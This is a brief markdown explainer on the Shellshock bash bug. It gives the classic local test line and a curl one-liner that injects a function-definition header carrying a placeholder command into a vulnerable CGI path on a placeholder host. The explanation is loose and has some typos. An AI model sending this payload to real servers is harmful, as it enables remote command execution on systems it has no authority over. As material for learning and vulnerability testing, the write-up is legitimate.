## Description 
Shellshock is a common bug utilizing the way *Nix systems read to execute code. This is due to bash not stopping after an environment variable is set. Such that an empty environment variable `x='() { :;};` isn't the end of the parsing for the system. This allows for the well known: <br>
`x='() { :;}; echo vulnerable' bash -c "echo test"` which allows for the command "echo" to be remotely. This expands to other OS commands. 

## Current Creations:
`curl -H 'Test: () { :; }; echo ; echo ; [location of command] [argument(s)]' bash -s :''  http://host/[Vulnirable Area]`<br>
This one liner submits a header containing `Test: () { :; }; echo ; echo ; [location of command] [argument(s)]' bash -s :'' `to `http://host/[Vulnirable Area]`. Like in the description section, this syntax following a familiar `x='() { :;}; echo vulnerable' bash -c "echo test"` syntax. 